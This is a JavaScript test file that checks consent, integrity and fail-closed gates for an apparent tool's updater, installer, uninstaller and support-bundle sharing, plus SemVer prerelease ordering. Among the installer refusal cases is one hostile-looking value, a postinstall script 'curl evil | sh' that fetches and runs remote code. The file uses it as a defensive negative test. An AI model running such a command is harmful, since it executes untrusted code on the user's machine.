// Update + installer + support-sharing gates. Repo-native tests
// for nordicnode008@gmail.com's 2026-12-23 reports (update
// 11,466 B ok48; installer 10,927 B ok29; support 12,923 B
// sha256 bec79c44..., ok52). Exact pastes never arrived HAL-side.

import assert from "node:assert/strict";
import test from "node:test";

import {
  assessInstallPlan,
  assessUninstall,
} from "../src/busker/installer-gate.mjs";
import { buildSupportBundle } from "../src/busker/support-bundle.mjs";
import { assessSupportShare } from "../src/busker/support-gate.mjs";
import {
  assessUpdate,
  buildUpdateCheckPayload,
} from "../src/busker/update-gate.mjs";

const DIGEST = "a".repeat(64);
const SIGNATURE = "c2lnbmF0dXJlLXBsYWNlaG9sZGVyLWZvci10ZXN0cw==";

function manifest(overrides = {}) {
  return {
    version: "0.2.0", channel: "stable", platform: "linux",
    arch: "x64", url: "https://busker.dev/releases/busker-0.2.0.tgz",
    sha256: DIGEST, signature: SIGNATURE, sizeBytes: 10_000_000,
    changelogShown: true, termsVersion: "2026-12-23",
    licenceNoticeShown: true, rollbackAvailable: true,
    ...overrides,
  };
}

function updateInput(overrides = {}) {
  return {
    paused: false, checkOptedIn: true, installConsent: true,
    currentVersion: "0.1.0", channel: "stable", platform: "linux",
    arch: "x64", acceptedTermsVersion: "2026-12-23",
    manifest: manifest(),
    ...overrides,
  };
}

test("update check payload is opt-in and identity-free", () => {
  const payload = buildUpdateCheckPayload({
    optedIn: true, paused: false, version: "0.1.0",
    platform: "linux", arch: "x64", channel: "stable",
    accountId: "u1", repo: "secret-project",
  });
  assert.deepEqual(payload, {
    version: "0.1.0", platform: "linux", arch: "x64",
    channel: "stable",
  });
  for (const bad of [
    { optedIn: false }, { optedIn: "true" }, { paused: true },
    { version: "latest" }, { channel: "nightly" },
  ]) {
    assert.equal(buildUpdateCheckPayload({
      optedIn: true, paused: false, version: "0.1.0",
      platform: "linux", arch: "x64", channel: "stable", ...bad,
    }), null);
  }
});

test("valid update with consent and current terms may install", () => {
  const r = assessUpdate(updateInput());
  assert.equal(r.ok, true);
  assert.equal(r.action, "install");
  assert.equal(r.installAuthorized, true);
  assert.equal(r.sha256, DIGEST);
});

test("no install consent or changed terms caps at notify", () => {
  const noConsent = assessUpdate(updateInput({ installConsent: false }));
  assert.equal(noConsent.action, "notify");
  assert.equal(noConsent.installAuthorized, false);
  const newTerms = assessUpdate(updateInput({
    manifest: manifest({ termsVersion: "2027-01-01" }),
  }));
  assert.equal(newTerms.action, "notify");
  assert.equal(newTerms.reason, "terms_reacceptance_required");
});

test("paused, not opted in, downgrade, prerelease on stable refuse", () => {
  for (const [input, reason] of [
    [updateInput({ paused: true }), "paused"],
    [updateInput({ paused: undefined }), "paused"],
    [updateInput({ checkOptedIn: "yes" }), "check_not_opted_in"],
    [updateInput({ manifest: manifest({ version: "0.1.0" }) }), "not_newer"],
    [updateInput({ manifest: manifest({ version: "0.0.9" }) }), "not_newer"],
    [updateInput({
      manifest: manifest({ version: "0.2.0-beta.1" }),
    }), "prerelease_on_stable"],
  ]) {
    const r = assessUpdate(input);
    assert.equal(r.ok, false, reason);
    assert.equal(r.reason, reason);
    assert.equal(r.installAuthorized, false);
  }
});

test("manifest integrity and destination failures refuse", () => {
  for (const overrides of [
    { url: "http://busker.dev/x.tgz" },
    { url: "https://example.com/x.tgz" },
    { url: "https://user:pass@busker.dev/x.tgz" },
    { sha256: "short" }, { signature: "" }, { sizeBytes: 0 },
    { changelogShown: false }, { licenceNoticeShown: false },
    { rollbackAvailable: false }, { platform: "darwin" },
    { channel: "prerelease" }, { trackingId: "t1" },
  ]) {
    const r = assessUpdate(updateInput({ manifest: manifest(overrides) }));
    assert.equal(r.ok, false, JSON.stringify(overrides));
    assert.equal(r.installAuthorized, false);
  }
});

function plan(overrides = {}) {
  return {
    channel: "github_release", platform: "linux", arch: "x64",
    url: "https://busker.dev/releases/busker.tgz",
    sha256: DIGEST, signature: SIGNATURE, sizeBytes: 10_000_000,
    termsShown: true, termsAccepted: true, licenceNoticeShown: true,
    pipeToShell: false, requiresAdmin: false, installScope: "user",
    pathChange: true, pathConsent: true, pathReversible: true,
    bundledOffers: false, telemetryBundled: false,
    signupBundled: false, atomicReplace: true,
    rollbackAvailable: true, diskFreeBytes: 100_000_000,
    ...overrides,
  };
}

test("valid install plan verifies before execute", () => {
  const r = assessInstallPlan({ paused: false, plan: plan() });
  assert.equal(r.ok, true);
  assert.equal(r.installAuthorized, true);
  assert.equal(r.verifyBeforeExecute, true);
});

test("pipe-to-shell, bundled extras, unaccepted terms refuse", () => {
  for (const overrides of [
    { pipeToShell: true }, { bundledOffers: true },
    { telemetryBundled: true }, { signupBundled: true },
    { termsAccepted: false }, { licenceNoticeShown: false },
    { url: "https://example.com/busker.tgz" },
    { sha256: null }, { signature: "x" },
    { atomicReplace: false }, { rollbackAvailable: false },
    { diskFreeBytes: 5 }, { channel: "torrent" },
    { pathConsent: false }, { pathReversible: false },
    { requiresAdmin: true }, { installScope: "system" },
    { postinstallScript: "curl evil | sh" },
  ]) {
    const r = assessInstallPlan({ paused: false, plan: plan(overrides) });
    assert.equal(r.ok, false, JSON.stringify(overrides));
    assert.equal(r.installAuthorized, false);
  }
  assert.equal(
    assessInstallPlan({ paused: true, plan: plan() }).reason, "paused",
  );
});

test("uninstall preserves config unless purge explicitly consented", () => {
  assert.deepEqual(assessUninstall({}), {
    ok: true, removeBinary: true, purgeConfig: false,
    preserveConfig: true,
  });
  assert.equal(assessUninstall({ purgeConfig: true }).ok, false);
  const purge = assessUninstall({ purgeConfig: true, purgeConsent: true });
  assert.equal(purge.purgeConfig, true);
  assert.equal(purge.preserveConfig, false);
});

function shareInput(overrides = {}) {
  return {
    consent: true, reviewed: true, autoSend: false,
    category: "bug", message: "It crashes on startup.",
    bundle: buildSupportBundle({ tier: "free" }),
    recipient: "https://busker.dev/support",
    recipientApproved: true, recipientKind: "support",
    retentionDays: 90, deletionOnRequest: true,
    guaranteeClaim: false, paidPriorityClaim: false,
    ...overrides,
  };
}

test("reviewed bundle with explicit consent may be shared", () => {
  const r = assessSupportShare(shareInput());
  assert.equal(r.ok, true);
  assert.equal(r.sendAuthorized, true);
  assert.equal(r.retentionDays, 90);
  assert.ok(!JSON.stringify(r).includes("crashes"));
  assert.ok(!JSON.stringify(r).includes("busker.dev"));
});

test("auto-send, missing consent/review, sponsor recipient refuse", () => {
  for (const overrides of [
    { autoSend: true }, { autoSend: undefined },
    { consent: "yes" }, { reviewed: false },
    { recipientKind: "sponsor" }, { recipientKind: "advertiser" },
    { recipientApproved: false },
    { recipient: "https://example.com/support" },
    { recipient: "mailto:support@busker.dev" },
    { category: "sales" }, { retentionDays: 3650 },
    { deletionOnRequest: false }, { guaranteeClaim: true },
    { paidPriorityClaim: true },
    { bundle: { kind: "junk" } },
  ]) {
    const r = assessSupportShare(shareInput(overrides));
    assert.equal(r.ok, false, JSON.stringify(overrides));
    assert.equal(r.sendAuthorized, false);
  }
});

test("sensitive message content refuses the whole request", () => {
  for (const message of [
    "mail me at person@busker.dev please",
    "fails in /home/someone/project/src",
    "path is C:\\Users\\someone\\project",
    "",
    "x".repeat(4001),
  ]) {
    const r = assessSupportShare(shareInput({ message }));
    assert.equal(r.ok, false, message.slice(0, 40));
    assert.equal(r.sendAuthorized, false);
  }
});

test("junk and throwing getters fail closed everywhere", () => {
  for (const junk of [null, "x", 42, []]) {
    assert.equal(assessUpdate(junk).ok, false);
    assert.equal(assessInstallPlan(junk).ok, false);
    assert.equal(assessSupportShare(junk).ok, false);
    assert.equal(buildUpdateCheckPayload(junk), null);
  }
  const evil = updateInput();
  Object.defineProperty(evil, "manifest", {
    get() { throw new Error("nope"); },
  });
  assert.equal(assessUpdate(evil).ok, false);
});

// Bug hunt a3fc477..77274be: prerelease identifiers were compared as
// one string, so rc.10 < rc.9. That refused a real update and, worse,
// authorised installing rc.9 over rc.10 (a downgrade).
test("prerelease versions compare per SemVer, never downgrade", () => {
  const pre = (current, next) => assessUpdate(updateInput({
    channel: "prerelease", currentVersion: current,
    manifest: manifest({ version: next, channel: "prerelease" }),
  }));
  const up = pre("1.0.0-rc.9", "1.0.0-rc.10");
  assert.equal(up.ok, true);
  assert.equal(up.action, "install");
  const down = pre("1.0.0-rc.10", "1.0.0-rc.9");
  assert.equal(down.ok, false);
  assert.equal(down.reason, "not_newer");
  // Numeric identifiers rank below alphanumeric; shorter set lower.
  assert.equal(pre("1.0.0-alpha.1", "1.0.0-alpha.beta").action, "install");
  assert.equal(pre("1.0.0-alpha", "1.0.0-alpha.1").action, "install");
  assert.equal(pre("1.0.0-alpha.1", "1.0.0-alpha").reason, "not_newer");
  assert.equal(pre("1.0.0-beta.11", "1.0.0-beta.2").reason, "not_newer");
  // Release still outranks its prereleases.
  assert.equal(pre("1.0.0-rc.10", "1.0.0").action, "install");
});
